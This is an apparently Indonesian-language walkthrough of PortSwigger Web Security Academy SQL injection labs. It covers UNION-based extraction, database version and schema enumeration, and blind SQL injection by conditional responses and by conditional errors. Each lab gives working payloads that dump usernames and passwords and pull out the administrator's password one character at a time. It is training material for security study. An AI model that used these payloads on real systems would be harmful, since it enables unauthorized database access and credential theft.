![Burp — sadap and Repeater](images/lab-0.6-union-multiple-values/intercept-and-repeater-0.6.png)

![Repeater — single quote error](images/lab-0.6-union-multiple-values/error-0.6.png)

![Repeater — komentar dengan --](images/lab-0.6-union-multiple-values/comments-0.6.png)

![Repeater — ORDER BY 1](images/lab-0.6-union-multiple-values/ORDER-BY-1-0.6.png)

![Repeater — ORDER BY 2](images/lab-0.6-union-multiple-values/ORDER-BY-2-0.6.png)

![Repeater — ORDER BY 3 error](images/lab-0.6-union-multiple-values/error-in-ORDER-BY-3-0.6.png)

![Repeater — UNION 'A','B' error](images/lab-0.6-union-multiple-values/error-change-tables-input-string-0.6.png)

![Repeater — UNION NULL,NULL](images/lab-0.6-union-multiple-values/success-change-tables-input-null-0.6.png)

![Repeater — UNION NULL,'B'](images/lab-0.6-union-multiple-values/success-change-tables-input-string-b-0.6.png)

![Cheat sheet — string concatenation](images/lab-0.6-union-multiple-values/portswigger-string-concatenation-reference-0.6.png)

![Reference — SQL concatenation sintaks](images/lab-0.6-union-multiple-values/opsgrep-string-concatenation-references-0.6.png)

![Repeater — UNION username,password error](images/lab-0.6-union-multiple-values/union-select-statments-error-0.6.png)

![Repeater — single | error](images/lab-0.6-union-multiple-values/error-input-|-string-concatenation-0.6.png)

![Repeater — || concatenation berhasil](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||-string-concatenation-0.6.png)

![Repeater — ||| error](images/lab-0.6-union-multiple-values/error-input-|||-string-concatenation-0.6.png)

![Repeater — |||| error](images/lab-0.6-union-multiple-values/error-input-||||-string-concatenation-0.6.png)

![Repeater — ||''|| berhasil](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||''||-string-concatenation-0.6.png)

![Repeater — ||'_'|| separator](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||'_'||-string-concatenation-0.6.png)

![Repeater — ||'+'|| separator](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||'+'||-string-concatenation-0.6.png)

![Repeater — ||'~'|| separator](images/lab-0.6-union-multiple-values/success-spawn-users-password-input-||'~'||-string-concatenation-0.6.png)

![Login — administrator](images/lab-0.6-union-multiple-values/login-0.6.png)

![Lab solved — login sebagai administrator](images/lab-0.6-union-multiple-values/success-login-0.6.png)

##### Tutorial

1. Kirim request `category=Pets` ke **Repeater**.
2. `category=Pets' ORDER BY 3--` → error (dua kolom).
3. `category=Pets' UNION SELECT NULL,'B'--` → `200` (kolom kedua teks).
4. `category=Pets' UNION SELECT NULL,username||password from users--` → `200`.
5. Tambah separator: `category=Pets' UNION SELECT NULL,username||'_'||password from users--`.
6. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary> 15. SQL Injection UNION Attack: Retrieving Multiple Values in a Single Column | PortSwigger Lab — Michael Sommer</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=b5spqjjsxnw
Tujuan: Dalam video ini kita menyelesaikan lab PortSwigger Web Security Academy "SQL injection UNION attack, retrieving multiple values in a single column" – serangan UNION di mana kueri hanya memberi kita satu kolom teks yang bisa dipakai, tapi kita ingin dua data keluar darinya.
</details>

<details>
<summary>16. SQL Injection - Lab #6 SQL injection UNION attack, retrieving multiple values in a single column — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=yRVYoqR9vrI
Tujuan: Dalam video ini, kita membahas Lab #6 di trek SQL injection Web Security Academy. Lab ini berisi kerentanan SQL injection di field kategori produk. Untuk menyelesaikan lab, kita melakukan serangan UNION based SQL injection yang mengambil username dan password pengguna aplikasi dalam satu kolom.

</details>

<details>
<summary> 17. SQL Retrieving Multiple Values in Single Column - String Concatenation in SQL — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=lu_8CT0JwZs
Tujuan: Dalam video ini kita menyelesaikan Lab Burp Suite Web Academy 'SQL Injection Union Attack - Retrieving Multiple Values in a Single Column'.
</details>

</details>

Untuk mengeksploitasi kerentanan SQL injection, sering perlu menemukan informasi tentang basis data. Ini termasuk:

- Tipe dan versi software basis data.
- Tabel dan kolom yang dimiliki basis data.

### Memeriksa Basis Data dalam Serangan SQL Injection

Untuk mengeksploitasi kerentanan SQL injection, sering perlu menemukan informasi tentang basis data. Ini termasuk:

- Tipe dan versi software basis data.
- Tabel dan kolom yang dimiliki basis data.

#### Mengkueri Tipe dan Versi Basis Data

Anda berpotensi bisa mengidentifikasi tipe dan versi basis data dengan menyuntikkan kueri khusus provider untuk lihat apakah salah satunya berhasil.

Berikut adalah beberapa kueri untuk menentukan versi basis data untuk beberapa tipe basis data populer:

| Tipe Basis Data | Kueri |
| --- | --- |
| Microsoft SQL Server | `SELECT @@version` |
| MySQL | `SELECT @@version` |
| Oracle | `SELECT * FROM v$version` |
| PostgreSQL | `SELECT version()` |

Misalnya, Anda bisa menggunakan serangan `UNION` dengan input berikut:
```sql
' UNION SELECT @@version--
```

Ini mungkin mengembalikan output berikut. Dalam kasus ini, Anda bisa mengonfirmasi basis data adalah Microsoft SQL Server dan melihat versinya:
```txt
Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64)
Mar 18 2018 09:11:49
Copyright (c) Microsoft Corporation
Standard Edition (64-bit) on Windows Server 2016 Standard 10.0 <X64> (Build 14393: ) (Hypervisor)
```

##### Lab: Serangan SQL Injection, Mengkueri Tipe dan Versi Basis Data di MySQL dan Microsoft

Lab ini berisi kerentanan SQL injection di filter kategori produk. Anda bisa menggunakan serangan UNION untuk mengambil hasil dari kueri yang disuntikkan.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.7</summary>

Untuk menyelesaikan lab, tampilkan string versi basis data.

> **Catatan:** Anda bisa menemukan beberapa payload berguna di [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: query tipe dan versi database — belum selesai](images/lab-0.7-database-version/open-labs-0.7.png)

![Toko — Gifts kategori](images/lab-0.7-database-version/gift-parameter-0.7.png)

![Burp — HTTP history ke Repeater](images/lab-0.7-database-version/http-history-to-repeater-0.7.png)

![Repeater — single quote error](images/lab-0.7-database-version/error-0.7.png)

![Repeater — komentar error](images/lab-0.7-database-version/error-comment-0.7.png)

![Repeater — comment --+ berhasil](images/lab-0.7-database-version/success-comment-0.7.png)

![Repeater — ORDER BY 1](images/lab-0.7-database-version/order-by-1-0.7.png)

![Repeater — ORDER BY 2](images/lab-0.7-database-version/order-by-2-0.7.png)

![Repeater — ORDER BY 3 error](images/lab-0.7-database-version/error-order-by-3.0.7.png)

![Repeater — UNION SELECT NULL,NULL](images/lab-0.7-database-version/give-union-select-null-null-0.7.png)

![Repeater — UNION 'VULN','VULN'](images/lab-0.7-database-version/input-string-vuln-0.7.png)

![Cheat sheet — query versi database](images/lab-0.7-database-version/cheatsheet-0.7.png)

![Repeater — UNION SELECT @@version](images/lab-0.7-database-version/check-version-0.7.png)

##### Tutorial

1. Kirim request `category=Gifts` ke **Repeater**.
2. `category=Gifts'--+` → `200`; `category=Gifts' ORDER BY 3--+` → error (dua kolom).
3. `category=Gifts' UNION SELECT NULL,NULL--+` → `200`.
4. `category=Gifts' UNION SELECT @@version,'VULN'--+` → string versi tampil — **lab selesai**.

##### Referensi

<details>
<summary> 18. SQL Injection: Querying the Database Type and Version on MySQL and Microsoft | PortSwigger Lab — Michael Sommer</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=7afmKPDaZtw
Tujuan: Dalam episode ini, kita membawa SQL injection melampaui ekstraksi data dan menggunakannya untuk melewati autentikasi sepenuhnya. Dengan menyadap permintaan login di Burp Suite dan memanipulasi field username, kita login sebagai akun administrator — tanpa pernah mengetahui, atau memerlukan, kata sandi yang benar.
</details>

<details>
<summary>19. SQL Injection - Lab #8 SQLi attack, querying the database type and version on MySQL & Microsoft — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=MFTk_LNRW0g
Tujuan: Lab ini berisi kerentanan SQL injection di field kategori produk. Untuk menyelesaikan lab, kita melakukan serangan UNION based SQL injection yang mengkueri tipe dan versi basis data di database Microsoft dan MySQL.

</details>

<details>
<summary> 20. SQL Injection Attack - Querying the Database Type and Version MySQL and Microsoft — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=4UxUpsCZQfI
Tujuan: Dalam lab keamanan siber ini kita menjalankan serangan SQL injection di mana kita mengkueri versi MYSQL dari basis data yang berjalan di back end. 
</details>

</details>

#### Melihat Isi Basis Data

Kebanyakan tipe basis data (kecuali Oracle) memiliki sekumpulan view yang disebut information schema. Ini memberikan informasi tentang basis data.

Misalnya, Anda bisa mengkueri `information_schema.tables` untuk melihat daftar tabel di basis data:

```sql
SELECT * FROM information_schema.tables
```

Ini mengembalikan output seperti berikut:
```txt
TABLE_CATALOG  TABLE_SCHEMA  TABLE_NAME  TABLE_TYPE
=====================================================
MyDatabase     dbo           Products    BASE TABLE
MyDatabase     dbo           Users       BASE TABLE
MyDatabase     dbo           Feedback    BASE TABLE
```

Output ini menunjukkan ada tiga tabel, bernama `Products`, `Users`, dan `Feedback`.

Kemudian Anda bisa mengkueri `information_schema.columns` untuk melihat kolom di tabel individual:

```sql
SELECT * FROM information_schema.columns WHERE table_name = 'Users'
```

Ini mengembalikan output seperti berikut:

```txt
TABLE_CATALOG  TABLE_SCHEMA  TABLE_NAME  COLUMN_NAME  DATA_TYPE
=================================================================
MyDatabase     dbo           Users       UserId       int
MyDatabase     dbo           Users       Username     varchar
MyDatabase     dbo           Users       Password     varchar
```

Output ini menampilkan kolom di tabel yang ditentukan dan tipe data setiap kolom.

##### Lab: Serangan SQL Injection, Melihat Isi Basis Data pada Non-Oracle Database

Lab ini berisi kerentanan SQL injection di filter kategori produk. Hasil dari kueri dikembalikan di respons aplikasi jadi Anda bisa menggunakan serangan UNION untuk mengambil data dari tabel lain.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.8</summary>

Aplikasi punya fungsi login, dan basis data berisi tabel yang menyimpan username dan password. Anda perlu menentukan nama tabel ini dan kolomnya, lalu mengambil isi tabel untuk mendapatkan username dan password semua pengguna.

Untuk menyelesaikan lab, login sebagai pengguna `administrator`.

> **Catatan:** Anda bisa menemukan beberapa payload berguna di [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: daftar isi database (non-Oracle) — belum selesai](images/lab-0.8-database-contents/open-lab-0.8.png)

![Toko — Gifts dengan proxy](images/lab-0.8-database-contents/params-gift-active-proxy-0.8.png)

![Burp — kirim ke Repeater](images/lab-0.8-database-contents/send-repeater-0.8.png)

![Repeater — single quote error](images/lab-0.8-database-contents/test-error-0.8.png)

![Repeater — comment --](images/lab-0.8-database-contents/test-comment-0.8.png)

![Repeater — ORDER BY 1](images/lab-0.8-database-contents/test-order-by-1-0.8.png)

![Repeater — ORDER BY 2](images/lab-0.8-database-contents/test-order-by-2-0.8.png)

![Repeater — ORDER BY 3 error](images/lab-0.8-database-contents/error-order-by-3-0.8.png)

![Repeater — UNION NULL,NULL](images/lab-0.8-database-contents/test-union-null-0.8.png)

![Repeater — UNION 'A','B'](images/lab-0.8-database-contents/test-union-string-0.8.png)

![Repeater — daftar information_schema.tables](images/lab-0.8-database-contents/test-listing-tables-0.8.png)

![Repeater — temukan tabel users](images/lab-0.8-database-contents/find-users-tables-0.8.png)

![Repeater — ambil kolom kredensial](images/lab-0.8-database-contents/success-get-credential-columns-0.8.png)

![Toko — kredensial administrator bocor](images/lab-0.8-database-contents/success-get-credential-administrator-0.8.png)

![Verify — administrator credentials](images/lab-0.8-database-contents/verify-credentials-0.8.png)

![Lab solved — login sebagai administrator](images/lab-0.8-database-contents/success-login-credentials-0.8.png)

##### Tutorial

1. Kirim request `category=Gifts` ke **Repeater**; `ORDER BY 3--` → error (dua kolom).
2. `category=Gifts' UNION SELECT table_name,NULL FROM information_schema.tables--` → menemukan `users_zywkdp`.
3. Nama kolom: `username_ulybzn` dan `password_vvuamg`.
4. `category=Gifts' UNION SELECT username_ulybzn,password_vvuamg FROM users_zywkdp--`.
5. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary> 21. List Database Content For Further Exploitation! — Intigriti</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=cC0_pFyvFtA 
Tujuan: kita akan melihat cara memeriksa basis data untuk tabel dan kolom yang bisa lebih lanjut digunakan di payload UNION.
</details>

<details>
<summary>22. SQL Injection - Lab #9 SQL injection attack, listing the database contents on non Oracle databases — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=JduM_dO8glw
Tujuan: Lab ini berisi kerentanan SQL injection di field kategori produk. Untuk menyelesaikan lab, kita melakukan serangan UNION based SQL injection pada database PostgreSQL yang mengambil username dan password semua pengguna aplikasi.

</details>

<details>
<summary> 23. SQL Injection: Listing Database Contents on Non-Oracle Databases | PortSwigger (OLD) — Michael Sommer</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=Kd810Iiv1dM
Tujuan: Episode ini adalah payoff untuk semua yang kita bangun di dua lab sebelumnya. Begitu kita konfirmasi kita tidak berurusan dengan Oracle, kita pakai `information_schema` — skema metadata standar, read-only, yang dibagi oleh MySQL, PostgreSQL, dan Microsoft SQL Server — untuk jalanin jalur penuh dari UNION-based SQL injection ke credential dump lengkap.

Kita enumerate tabel basis data lewat `information_schema.tables`, sempitkan ke kolom tabel spesifik lewat `information_schema.columns`, dan akhirnya ekstrak username dan password yang bekerja langsung lewat injeksi. Kita tutup lab dengan login sebagai `administrator` pakai kredensial yang baru kita tarik dari basis data — tidak butuh pesan error sama sekali, cuma satu sintaks konsisten yang bekerja identik di tiga engine basis data paling umum.

</details>

</details>

## Blind SQL Injection

Di bagian ini, kita jelaskan teknik untuk menemukan dan mengeksploitasi kerentanan blind SQL injection.

### Apa Itu Blind SQL Injection?

Blind SQL injection terjadi saat aplikasi rentan terhadap SQL injection, tapi respons HTTP-nya tidak berisi hasil dari kueri SQL yang relevan atau detail error basis data.

Banyak teknik seperti serangan `UNION` tidak efektif dengan kerentanan blind SQL injection. Ini karena mereka bergantung pada kemampuan melihat hasil kueri yang disuntikkan di dalam respons aplikasi. Masih memungkinkan mengeksploitasi blind SQL injection untuk akses data tidak sah, tapi teknik berbeda harus digunakan.

### Mengeksploitasi Blind SQL Injection dengan Memicu Respons Kondisional

Pertimbangkan aplikasi yang pakai cookie untuk mengumpulkan analitik penggunaan. Permintaan ke aplikasi menyertakan header cookie seperti ini:
```txt
Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4
```

Saat permintaan berisi cookie `TrackingId` diproses, aplikasi pakai kueri SQL untuk menentukan apakah ini user yang dikenal:
```sql
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'
```

Kueri ini rentan SQL injection, tapi hasil dari kueri tidak dikembalikan ke user. Namun, aplikasi berperilaku berbeda tergantung apakah kueri mengembalikan data. Jika Anda kirim `TrackingId` yang dikenali, kueri mengembalikan data dan Anda terima pesan "Welcome back" di respons.

Perilaku ini cukup untuk mengeksploitasi kerentanan blind SQL injection. Anda bisa mengambil info dengan memicu respons berbeda secara kondisional, bergantung pada kondisi yang disuntikkan.

#### Mengeksploitasi Blind SQL Injection dengan Memicu Respons Kondisional - Lanjutan

Untuk memahami cara eksploit ini kerja, asumsikan dua permintaan dikirim berisi nilai cookie `TrackingId` berikut secara bergantian:

```txt
…xyz' AND '1'='1
…xyz' AND '1'='2
```

- Nilai pertama menyebabkan kueri mengembalikan hasil, karena kondisi `AND '1'='1` yang disuntikkan adalah true. Sebagai hasilnya, pesan "Welcome back" ditampilkan.
- Nilai kedua menyebabkan kueri tidak mengembalikan hasil, karena kondisi yang disuntikkan adalah false. Pesan "Welcome back" tidak ditampilkan.

Ini memungkinkan kita menentukan jawaban dari kondisi yang disuntikkan, dan mengekstrak data satu potong per satu waktu.

Misalnya, asumsikan ada tabel bernama `Users` dengan kolom `Username` dan `Password`, dan user bernama `Administrator`. Anda bisa menentukan password untuk user ini dengan mengirim serangkaian input untuk menguji password satu karakter per satu waktu.

Untuk melakukannya, mulai dengan input berikut:

```sql
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm
```

Ini mengembalikan pesan "Welcome back", menandakan kondisi yang disuntikkan true, dan jadi karakter pertama password lebih besar dari `m`.

Berikutnya, kita kirim input berikut:

```sql
xyz ' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't
```

Ini tidak mengembalikan pesan "Welcome back", menandakan kondisi yang disuntikkan false, dan jadi karakter pertama password tidak lebih besar dari `t`.

Akhirnya, kita kirim input berikut, yang mengembalikan pesan "Welcome back", dengan itu mengonfirmasi bahwa karakter pertama password adalah `s`:

```sql
xyz ' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's
```

Kita bisa lanjutkan proses ini untuk secara sistematis menentukan password penuh untuk user `Administrator`.

> **Catatan:** Fungsi `SUBSTRING` disebut `SUBSTR` di beberapa tipe basis data. Untuk detail lebih lanjut, lihat SQL injection cheat sheet.

##### Lab: Blind SQL Injection dengan Respons Kondisional

Lab ini berisi kerentanan blind SQL injection. Aplikasi pakai cookie tracking untuk analitik, dan menjalankan kueri SQL yang berisi nilai cookie yang dikirimkan.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.9</summary>

Hasil kueri SQL tidak dikembalikan, dan tidak ada pesan error yang ditampilkan. Tapi aplikasi menyertakan pesan `Welcome back` di halaman jika kueri mengembalikan baris manapun.

Basis data berisi tabel berbeda `users`, dengan kolom bernama `username` dan `password`. Anda perlu mengeksploitasi kerentanan blind SQL injection untuk mengetahui password user `administrator`.

> **Catatan:** Anda bisa menemukan beberapa payload berguna di [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: blind SQLi dengan respons kondisional — belum selesai](images/lab-0.9-blind-conditional-responses/open-lab-0.9.png)

![halaman login](images/lab-0.9-blind-conditional-responses/go-my-login-0.9.png)

![Burp — kirim TrackingId ke Repeater](images/lab-0.9-blind-conditional-responses/send-repeater-0.9.png)

![Repeater — request TrackingId normal](images/lab-0.9-blind-conditional-responses/test-request-normal-0.9.png)

![Repeater — tanda kutip tunggal menyembunyikan Welcome back](images/lab-0.9-blind-conditional-responses/test-single-quote-welcome-back-0.9.png)

![Repeater — --+ memulihkan Welcome back](images/lab-0.9-blind-conditional-responses/test-comment-0.9.png)

![Repeater — verifikasi tabel users](images/lab-0.9-blind-conditional-responses/verify-users-table-0.9.png)

![Repeater — LENGTH(password)>1](images/lab-0.9-blind-conditional-responses/test-length-gt-1-0.9.png)

![Repeater — LENGTH(password)>15](images/lab-0.9-blind-conditional-responses/test-length-gt-15-0.9.png)

![Repeater — LENGTH(password)>20 (false)](images/lab-0.9-blind-conditional-responses/test-length-gt-20-0.9.png)

![Repeater — LENGTH(password)>19](images/lab-0.9-blind-conditional-responses/test-length-gt-19-0.9.png)

![Repeater — SUBSTRING ekstraksi karakter](images/lab-0.9-blind-conditional-responses/test-substring-progress-0.9.png)

![Python — blind conditional responses skrip](images/lab-0.9-blind-conditional-responses/python-script-0.9.png)

![Python — running extraction skrip](images/lab-0.9-blind-conditional-responses/run-python-script-0.9.png)

![Login — administrator](images/lab-0.9-blind-conditional-responses/login-administrator-0.9.png)

![Lab solved — login sebagai administrator](images/lab-0.9-blind-conditional-responses/lab-solved-0.9.png)

##### Tutorial

1. Kirim request dengan cookie `TrackingId` ke **Repeater**.
2. `TrackingId=7Itm5DEgpF70MXu9'` → "Welcome back" hilang.
3. `TrackingId=7Itm5DEgpF70MXu9'--+` → pesan kembali.
4. `TrackingId=7Itm5DEgpF70MXu9' AND (SELECT 'a' FROM users LIMIT 1)='a'--+` → konfirmasi `users`.
5. Panjang: `...WHERE username='administrator' AND LENGTH(password)>19)='a'--+` (true) dan `>20` (false) → panjang 20.
6. Karakter: `...AND (SELECT SUBSTRING(password,1,1)='a' FROM users WHERE username='administrator')='a'--+`.
7. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary> 24. Blind SQL Injection - How Does It Work? — z3nshell</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=W3zvXK9i75A
Tujuan: Dalam video ini kita jelaskan konsep blind SQL injection dan memakai lab Burp Academy untuk contoh bagaimana kerentanan ini dieksploitasi. 
</details>

<details>
<summary>25. SQL Injection - Lab #11 Blind SQL injection with conditional responses — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=LBG_n9fr8sM
Tujuan: Lab ini berisi kerentanan blind SQL injection. Untuk menyelesaikan lab, kita melakukan serangan blind based SQL injection pada basis data yang mengambil password user administrator di aplikasi.

</details>

</details>

## Error-based SQL Injection

Error-based SQL injection merujuk pada kasus di mana Anda bisa memakai pesan error untuk mengekstrak atau menyimpulkan data sensitif dari basis data, bahkan dalam konteks blind. Kemungkinannya bergantung pada konfigurasi basis data dan tipe error yang bisa Anda picu:

- Anda mungkin bisa menginduksi aplikasi mengembalikan respons error spesifik berdasarkan hasil ekspresi boolean. Anda bisa mengeksploitasi ini seperti respons kondisional yang kita lihat di bagian sebelumnya. Untuk info lebih lanjut, lihat Exploiting blind SQL injection by triggering conditional errors.
- Anda mungkin bisa memicu pesan error yang mengeluarkan data yang dikembalikan kueri. Ini efektif mengubah kerentanan blind SQL injection yang lain jadi terlihat. Untuk info lebih lanjut, lihat Extracting sensitive data via verbose SQL error messages.

#### Mengeksploitasi Blind SQL Injection dengan Memicu Error Kondisional

Beberapa aplikasi menjalankan kueri SQL tapi perilakunya tidak berubah, apa pun apakah kueri mengembalikan data. Teknik di bagian sebelumnya tidak bakal kerja, karena menyuntikkan kondisi boolean berbeda tidak bikin perbedaan di respons aplikasi.

Sering memungkinkan untuk menginduksi aplikasi mengembalikan respons berbeda tergantung apakah error SQL terjadi. Anda bisa modifikasi kueri supaya menyebabkan error basis data hanya jika kondisi true. Sering, error yang tidak tertangani yang dilempar basis data menyebabkan perbedaan di respons aplikasi, seperti pesan error. Ini memungkinkan Anda menyimpulkan kebenaran kondisi yang disuntikkan.

#### Mengeksploitasi Blind SQL Injection dengan Memicu Error Kondisional - Lanjutan

Untuk lihat cara kerja, asumsikan dua request dikirim berisi nilai cookie `TrackingId` berikut secara bergantian:

```sql
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```

Input ini pakai kata kunci `CASE` untuk uji kondisi dan kembalikan ekspresi berbeda tergantung apakah ekspresi true:

- Dengan input pertama, ekspresi `CASE` evaluasi ke `'a'`, yang tidak menyebabkan error.
- Dengan input kedua, evaluasi ke `1/0`, yang menyebabkan error divide-by-zero.

Kalau error menyebabkan perbedaan di respons HTTP aplikasi, Anda bisa pakai ini untuk menentukan apakah kondisi yang disuntikkan true.

Pakai teknik ini, Anda bisa ambil data dengan uji satu karakter per satu waktu:

```sql
xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1,1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a
```

> **Catatan:** Ada cara berbeda memicu error kondisional, dan teknik berbeda bekerja terbaik di tipe basis data berbeda. Untuk detail lebih lanjut, lihat SQL injection cheat sheet.

##### Lab: Blind SQL Injection dengan Error Kondisional

Lab ini berisi kerentanan blind SQL injection. Aplikasi pakai cookie tracking untuk analitik, dan menjalankan kueri SQL yang berisi nilai cookie yang dikirimkan.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.10</summary>

Hasil kueri SQL tidak dikembalikan, dan aplikasi tidak merespons berbeda berdasarkan apakah kueri mengembalikan baris manapun, jika kueri SQL menyebabkan error, maka aplikasi mengembalikan pesan error custom.

Basis data berisi tabel berbeda bernama `users`, dengan kolom bernama `username` dan `password`. Anda perlu mengeksploitasi kerentanan blind SQL injection untuk mengetahui password user `administrator`.

Untuk menyelesaikan lab, login sebagai user `administrator`.

> **Catatan:** Lab ini pakai database Oracle. Untuk info lebih lanjut, lihat [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: blind SQLi dengan error kondisional — belum selesai](images/lab-0.10-blind-conditional-errors/01-access-lab-0.10.png)

![Buka halaman lab](images/lab-0.10-blind-conditional-errors/02-open-pages-0.10.png)

![Aktifkan proxy Burp](images/lab-0.10-blind-conditional-errors/03-activate-proxy-0.10.png)

![Burp — kirim request ke Repeater](images/lab-0.10-blind-conditional-errors/04-send-request-to-repeater-0.10.png)

![Repeater — single quote](images/lab-0.10-blind-conditional-errors/05-test-single-quote-0.10.png)

![Repeater — SQL comment --](images/lab-0.10-blind-conditional-errors/06-test-sql-comment-0.10.png)

![Repeater — kondisi true (500)](images/lab-0.10-blind-conditional-errors/07-test-true-condition-0.10.png)

![Repeater — kondisi false (200)](images/lab-0.10-blind-conditional-errors/08-test-false-condition-0.10.png)

![Repeater — LENGTH(password)>1](images/lab-0.10-blind-conditional-errors/09-password-length-greater-than-1-0.10.png)

![Repeater — LENGTH(password)>100](images/lab-0.10-blind-conditional-errors/10-password-length-greater-than-100-0.10.png)

![Python — hasil panjang password](images/lab-0.10-blind-conditional-errors/11-password-length-result-0.10.png)

![Python — length enumeration skrip](images/lab-0.10-blind-conditional-errors/12-password-length-enumeration-script-0.10.png)

![Repeater — SUBSTR character test](images/lab-0.10-blind-conditional-errors/13-test-substring-password-0.10.png)

![Python — character enumeration skrip](images/lab-0.10-blind-conditional-errors/14-password-character-enumeration-script-0.10.png)

![Python — password administrator diekstrak](images/lab-0.10-blind-conditional-errors/15-administrator-password-extracted-0.10.png)

![Login — administrator](images/lab-0.10-blind-conditional-errors/16-administrator-login-0.10.png)

![Lab solved — login sebagai administrator](images/lab-0.10-blind-conditional-errors/17-login-success-0.10.png)

##### Tutorial

1. Kirim request `TrackingId` ke **Repeater**.
2. Error kondisional (Oracle): `TrackingId=cf0TIM6uE9oXtwj5' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'--` → `500`; `(1=2)` → `200`.
3. Panjang: `...CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--`.
4. Karakter: `...CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE 'a' END ...='a'--`.
5. Login sebagai `administrator` — **lab selesai**.

##### Referensi

<details>
<summary> 26. Blind SQL Injection With Conditional Errors - Administrator Password Stolen — z3nshell</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=HjXUtCKm1FM
Tujuan: Dalam tutorial ini kita demonstrasikan serangan blind SQL injection pakai 'conditional errors'. Di mana kita memaksa server SQL bocorkan info dengan memaksa error saat kueri SQL cocok.
</details>

<details>
<summary>27. SQL Injection - Lab #12 - Blind SQL injection with conditional errors — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=_7w-KEP_K5w
Tujuan: Dalam video ini, kita bahas Lab #12 di trek SQL injection Web Security Academy. Lab ini berisi kerentanan blind SQL injection. Untuk menyelesaikan lab, kita melakukan serangan blind based SQL injection pada basis data yang mengambil password user administrator di aplikasi.
</details>

<details>
<summary>28. Blind SQL injection with conditional errors (Video solution, Audio) — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=HbaD3maRucc
Tujuan: Video ini menunjukkan solusi lab "Blind SQL injection with conditional errors" dari Web Security Academy (Portswigger)
</details>

</details>

#### Mengambil Data Sensitif lewat Pesan Error SQL Verbose

Misconfigurasi basis data kadang menghasilkan pesan error verbose. Ini bisa memberikan info yang berguna buat penyerang. Misalnya, pertimbangkan pesan error berikut, yang terjadi setelah menyuntikkan single quote ke parameter `id`.

```sql
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char
```

Ini menampilkan kueri penuh yang dibangun aplikasi pakai input kita. Kita bisa lihat kalau di sini kita menyuntikkan ke string single-quote di dalam statement `WHERE`. Ini memudahkan konstruksi kueri valid yang berisi payload berbahaya.

Mengomentari sisa kueri akan mencegah single-quote berlebihan merusak sintaks.

#### Mengambil Data Sensitif lewat Pesan Error SQL Verbose - Lanjutan

Kadang, Anda mungkin bisa menginduksi aplikasi generate pesan error yang berisi beberapa data yang dikembalikan kueri. Ini efektif mengubah kerentanan blind SQL injection yang lain jadi terlihat.

Anda bisa pakai fungsi `CAST()` untuk mencapai ini. Fungsi ini memungkinkan konversi satu tipe data ke tipe lain. Misalnya, bayangkan kueri yang berisi statement berikut:

```sql
CAST((SELECT example_column FROM example_table) AS int)
```

Sering, data yang mau Anda baca adalah string. Mencoba konversi ke tipe data tidak kompatibel, seperti `int`, mungkin menyebabkan error mirip berikut:

```sql
ERROR: invalid input syntax for type integer: "Example data"
```

Jenis kueri ini juga berguna kalau batas karakter mencegah Anda memicu respons kondisional.

##### Lab: Visible Error-based SQL Injection

Lab ini berisi kerentanan SQL injection. Aplikasi pakai cookie tracking untuk analitik, dan menjalankan kueri SQL yang berisi nilai cookie yang dikirimkan. Hasil kueri SQL tidak dikembalikan.

<details>
<summary>Detail Lab, Screenshot & Walkthrough 0.11</summary>

**Screenshots:**

![Lab: visible error-based SQL injection — belum selesai](images/lab-0.11-visible-error-based/01-access-lab-0.11.png)

![Burp — kirim TrackingId ke Repeater](images/lab-0.11-visible-error-based/02-send-to-repeater-0.11.png)

![Repeater — single quote](images/lab-0.11-visible-error-based/03-single-quote-0.11.png)

![Repeater — SQL comment --](images/lab-0.11-visible-error-based/04-sql-comments-0.11.png)

